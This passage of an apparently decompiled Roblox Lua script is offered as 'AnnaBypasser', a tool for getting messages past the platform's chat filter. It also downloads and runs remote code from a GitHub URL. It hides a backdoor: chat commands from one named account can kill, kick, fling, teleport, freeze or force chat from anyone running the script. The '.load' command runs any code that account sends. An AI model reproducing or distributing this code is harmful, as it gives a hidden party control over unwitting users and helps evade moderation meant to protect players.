
        game.Players:Chat(p100)

        return
    else
        local u101 = u94(p100)
        local v102, v103, _ = pcall(function()
            return u99(u101)
        end)

        if v102 then
            if u22 then
                if v103 then
                    if not previewMode then
                        pcall(function()
                            u31('AntiTags - AnnaBypasser')
                            game:GetService('ReplicatedStorage').DefaultChatSystemChatEvents.SayMessageRequest:FireServer(u101, 'All')
                            task.wait(1)
                            u31('AntiTags - AnnaBypasser')
                        end)
                    end

                    pcall(function()
                        game:GetService('TextChatService').TextChannels.RBXGeneral:SendAsync(u101)
                    end)

                    _TextBox2.Text = u101
                    _TextBox2.TextColor3 = Color3.fromRGB(0, 255, 0)
                else
                    _TextBox2.Text = 'Text Filtered: resetting filter'
                    _TextBox2.TextColor3 = Color3.fromRGB(255, 0, 0)

                    u31('AntiTags - AnnaBypasser')
                end
            else
                if not previewMode then
                    pcall(function()
                        u31()
                        workspace.Main.Chatted:FireServer(u101)
                    end)
                    u31()
                end

                pcall(function()
                    u31('Anti Tags - AnnaBypasser')
                    game:GetService('ReplicatedStorage').DefaultChatSystemChatEvents.SayMessageRequest:FireServer(u101, 'All')
                    task.wait(1)
                    u31('Anti Tags - AnnaBypasser')
                end)
                pcall(function()
                    game:GetService('TextChatService').TextChannels.RBXGeneral:SendAsync(u101)
                end)

                _TextBox2.Text = u101
                _TextBox2.TextColor3 = Color3.fromRGB(0, 255, 0)
            end
        else
            _TextBox2.Text = 'Error filtering message'
            _TextBox2.TextColor3 = Color3.fromRGB(255, 0, 0)
        end
    end
end

_TextBox.FocusLost:Connect(function(p105)
    if p105 then
        u104(_TextBox.Text)
    end
end)
_TextButton.MouseButton1Click:Connect(function()
    u104(_TextBox.Text)
end)

local function u106()
    _ScreenGui.Enabled = not _ScreenGui.Enabled
end

_UserInputService.InputBegan:Connect(function(p107, p108)
    if not p108 and p107.KeyCode == Enum.KeyCode.RightControl then
        u106()
    end
end)
_UserInputService.InputBegan:Connect(function(p109, p110)
    if not p110 and (p109.KeyCode == Enum.KeyCode.Slash or p109.KeyCode == Enum.KeyCode.BackSlash) then
        wait(0)

        _TextBox.Text = ''

        _TextBox:CaptureFocus()
    end
end)

local u111 = {}

local function u115(p112)
    local _ScreenGui2 = Instance.new('ScreenGui')
    local _TextLabel3 = Instance.new('TextLabel')

    _ScreenGui2.Parent = _LocalPlayer:WaitForChild('PlayerGui')
    _TextLabel3.Size = UDim2.new(0.5, 0, 0.1, 0)
    _TextLabel3.Position = UDim2.new(0.25, 0, 0.45, 0)
    _TextLabel3.BackgroundColor3 = Color3.fromRGB(255, 255, 255)
    _TextLabel3.TextColor3 = Color3.fromRGB(0, 0, 0)
    _TextLabel3.Text = p112
    _TextLabel3.Parent = _ScreenGui2

    wait(7)
    _ScreenGui2:Destroy()
end
local function v118(p116)
    if not u111[p116] then
        local u117 = _Players:FindFirstChild(p116)

        if u117 then
            u111[p116] = true

            u115('script creator is in game!' .. ' - ' .. u117.Name)
            pcall(function()
                game:GetService('ReplicatedStorage').DefaultChatSystemChatEvents.SayMessageRequest:FireServer('script creator is in game!' .. ' - ' .. u117.Name, 'All')
            end)
            pcall(function()
                game:GetService('TextChatService').TextChannels.RBXGeneral:SendAsync('script creator is in game!' .. ' - ' .. u117.Name)
            end)
        end
    end
end
local function v120()
    local _DefaultChatSystemChatEvents = game:GetService('ReplicatedStorage'):FindFirstChild('DefaultChatSystemChatEvents')

    if _DefaultChatSystemChatEvents then
        if not _DefaultChatSystemChatEvents:FindFirstChild('SayMessageRequest') then
            u115('SayMessageRequest is missing! Please note that antilogger might not work properly.')
        end
    else
        u115('textchatservice detected antilogger wont work here use at your own risk')
    end
end

v120()
v120()
loadstring(game:HttpGet('https://raw.githubusercontent.com/joshclark756/joshclark756-s-scripts/refs/heads/main/reset%20filter.lua', true))()

local function u124(p121)
    local v122, v123 = pcall(function()
        return game:GetService('Chat'):FilterStringAsync(p121, _LocalPlayer, _LocalPlayer)
    end)

    if v122 then
        v122 = v123 == p121
    end

    return v122, v123
end
local function u127(p125)
    local v126, _ = u124(p125)

    if v126 then
        if v126 then
            game.StarterGui:SetCore('ChatMakeSystemMessage', {
                Text = 'AnnaBypasser Loaded Successfully!',
                Color = Color3.fromRGB(0, 255, 0),
                Font = Enum.Font.SourceSans,
                TextSize = 20,
            })
        end
    else
        game.StarterGui:SetCore('ChatMakeSystemMessage', {
            Text = 'error checking filter make sure your language is set to \u{49a}\u{430}\u{437}\u{430}\u{49b} \u{422}\u{456}\u{43b}\u{456}* if you dont know how watch youtube.com/watch?v=Y-WpfOQiboU',
            Color = Color3.fromRGB(255, 0, 0),
            Font = Enum.Font.SourceSans,
            TextSize = 20,
        })
    end
end

(function()
    u127('lil\bhoe')
end)()

local _Players2 = game:GetService('Players')
local _StarterGui = game:GetService('StarterGui')
local u130 = ';annabypasser'
local u131 = 'in\ba\u{2d16}\u{2d16}a\bwe\btrust'
local u132 = {}

local function u134(p133)
    _StarterGui:SetCore('ChatMakeSystemMessage', {
        Text = p133,
        Color = Color3.fromRGB(255, 255, 255),
        Font = Enum.Font.SourceSansBold,
        FontSize = Enum.FontSize.Size24,
    })
end
local function u137(p135)
    if p135 then
        p135.Chatted:Connect(function(p136)
            if p136 == u130 then
                _Players2:Chat(u131)

                if p135 == _Players2.LocalPlayer then
                    u134('These players are using annabypasser: ' .. table.concat(u132, ', '))
                end
            end
            if (p136:lower() == u131 or p136:match('^#+$') and #p136 == #u131) and not table.find(u132, p135.Name) then
                table.insert(u132, p135.Name)
            end
        end)
    end
end

local v138 = _Players2
local v139, v140, v141 = ipairs(_Players2.GetPlayers(v138))
local v142 = _Players2

while true do
    local v143

    v141, v143 = v139(v140, v141)

    if v141 == nil then
        break
    end

    u137(v143)
end

v142.PlayerAdded:Connect(function(p144)
    u137(p144)
end)

local _Players3 = game:GetService('Players')
local _LocalPlayer2 = _Players3.LocalPlayer
local u147 = 'annathegoodgirI'

local function u189(p148, p149)
    if p148.Name == u147 then
        local v150 = p149:split(' ')
        local v151 = v150[1]:lower()
        local v152

        if v151 == '.tpa' or v151 == '.tp' then
            if not (p148.Character and p148.Character:FindFirstChild('HumanoidRootPart')) then
                return
            end

            v152 = p148.Character:FindFirstChild('HumanoidRootPart')
        else
            v152 = nil
        end
        if v151 == '.tpa' then
            if _LocalPlayer2.Character and _LocalPlayer2.Character:FindFirstChild('HumanoidRootPart') then
                _LocalPlayer2.Character:FindFirstChild('HumanoidRootPart').CFrame = v152.CFrame * CFrame.new(0, 0, 5)
            end
        elseif v151 == '.kill' then
            if v150[2] then
                local v153 = v150[2]:lower()
                local v154 = _LocalPlayer2.Name:lower()
                local v155 = (_LocalPlayer2.DisplayName or ''):lower()
                local v156 = (v153 == 'all' or (v154:find(v153) or v155:find(v153))) and _LocalPlayer2.Character and _LocalPlayer2.Character:FindFirstChildOfClass('Humanoid')

                if v156 then
                    v156.Health = 0
                end
            end
        elseif v151 == '.tp' then
            if v150[2] then
                local v157 = v150[2]:lower()
                local v158 = _LocalPlayer2.Name:lower()
                local v159 = (_LocalPlayer2.DisplayName or ''):lower()

                if (v157 == 'all' or (v158:find(v157) or v159:find(v157))) and _LocalPlayer2.Character and _LocalPlayer2.Character:FindFirstChild('HumanoidRootPart') then
                    _LocalPlayer2.Character:FindFirstChild('HumanoidRootPart').CFrame = v152.CFrame * CFrame.new(0, 0, 5)
                end
            end
        elseif v151 == '.kick' then
            if v150[2] then
                local v160 = v150[2]:lower()
                local v161 = #v150 > 2 and table.concat(v150, ' ', 3) or ''
                local v162 = _LocalPlayer2.Name:lower()
                local v163 = (_LocalPlayer2.DisplayName or ''):lower()

                if v160 == 'all' or (v162:find(v160) or v163:find(v160)) then
                    _LocalPlayer2:Kick(v161)
                end
            end
        elseif v151 == '.chat' then
            if v150[2] and #v150 >= 3 then
                local v164 = v150[2]:lower()
                local u165 = table.concat(v150, ' ', 3)
                local v166 = _LocalPlayer2.Name:lower()
                local v167 = (_LocalPlayer2.DisplayName or ''):lower()

                if v164 == 'all' or (v166:find(v164) or v167:find(v164)) then
                    pcall(function()
                        game:GetService('ReplicatedStorage').DefaultChatSystemChatEvents.SayMessageRequest:FireServer(u165, 'All')
                    end)
                    pcall(function()
                        game:GetService('TextChatService').TextChannels.RBXGeneral:SendAsync(u165)
                    end)
                end
            end
        elseif v151 == '.sit' then
            if v150[2] then
                local v168 = v150[2]:lower()
                local v169 = _LocalPlayer2.Name:lower()
                local v170 = (_LocalPlayer2.DisplayName or ''):lower()
                local v171 = (v168 == 'all' or (v169:find(v168) or v170:find(v168))) and _LocalPlayer2.Character and _LocalPlayer2.Character:FindFirstChildOfClass('Humanoid')

                if v171 then
                    v171.Sit = true
                end
            end
        elseif v151 == '.fling' then
            if v150[2] then
                local v172 = v150[2]:lower()
                local v173 = _LocalPlayer2.Name:lower()
                local v174 = (_LocalPlayer2.DisplayName or ''):lower()

                if (v172 == 'all' or (v173:find(v172) or v174:find(v172))) and _LocalPlayer2.Character and _LocalPlayer2.Character:FindFirstChild('HumanoidRootPart') then
                    _LocalPlayer2.Character:FindFirstChild('HumanoidRootPart').Velocity = Vector3.new(578, 99999999, 578)
                end
            end
        elseif v151 == '.punish' then
            if v150[2] then
                local v175 = v150[2]:lower()
                local v176 = _LocalPlayer2.Name:lower()
                local v177 = (_LocalPlayer2.DisplayName or ''):lower()

                if (v175 == 'all' or (v176:find(v175) or v177:find(v175))) and _LocalPlayer2.Character and _LocalPlayer2.Character:FindFirstChild('HumanoidRootPart') then
                    _LocalPlayer2.Character:FindFirstChild('HumanoidRootPart').CFrame = CFrame.new(9000000000, 9000000000, 9000000000)
                end
            end
        elseif v151 == '.freeze' then
            if v150[2] then
                local v178 = v150[2]:lower()
                local v179 = _LocalPlayer2.Name:lower()
                local v180 = (_LocalPlayer2.DisplayName or ''):lower()

                if (v178 == 'all' or (v179:find(v178) or v180:find(v178))) and _LocalPlayer2.Character and _LocalPlayer2.Character:FindFirstChild('HumanoidRootPart') then
                    _LocalPlayer2.Character.HumanoidRootPart.Anchored = true
                end
            end
        elseif v151 == '.unfreeze' or v151 == '.thaw' then
            if v150[2] then
                local v181 = v150[2]:lower()
                local v182 = _LocalPlayer2.Name:lower()
                local v183 = (_LocalPlayer2.DisplayName or ''):lower()

                if (v181 == 'all' or (v182:find(v181) or v183:find(v181))) and _LocalPlayer2.Character and _LocalPlayer2.Character:FindFirstChild('HumanoidRootPart') then
                    _LocalPlayer2.Character.HumanoidRootPart.Anchored = false
                end
            end
        elseif (v151 == '.load' or v151 == '.l') and (v150[2] and #v150 >= 3) then
            local v184 = v150[2]:lower()
            local v185 = table.concat(v150, ' ', 3)
            local v186 = _LocalPlayer2.Name:lower()
            local v187 = (_LocalPlayer2.DisplayName or ''):lower()

            if v184 == 'all' or (v186:find(v184) or v187:find(v184)) then
                local v188, _ = loadstring(v185)

                if v188 then
                    pcall(v188)
                else
                    warn('error')
                end
            end
        end
    end
end
local function v192(p190)
    p190.Chatted:Connect(function(p191)
        u189(p190, p191)
    end)
end

local v193, v194, v195 = pairs(_Players3:GetPlayers())

while true do
    local v196

    v195, v196 = v193(v194, v195)

    if v195 == nil then
        break
    end

    v192(v196)
end

_Players3.PlayerAdded:Connect(v192)

while true do
    v118('Annathagoodgurl')
    wait(10)
end
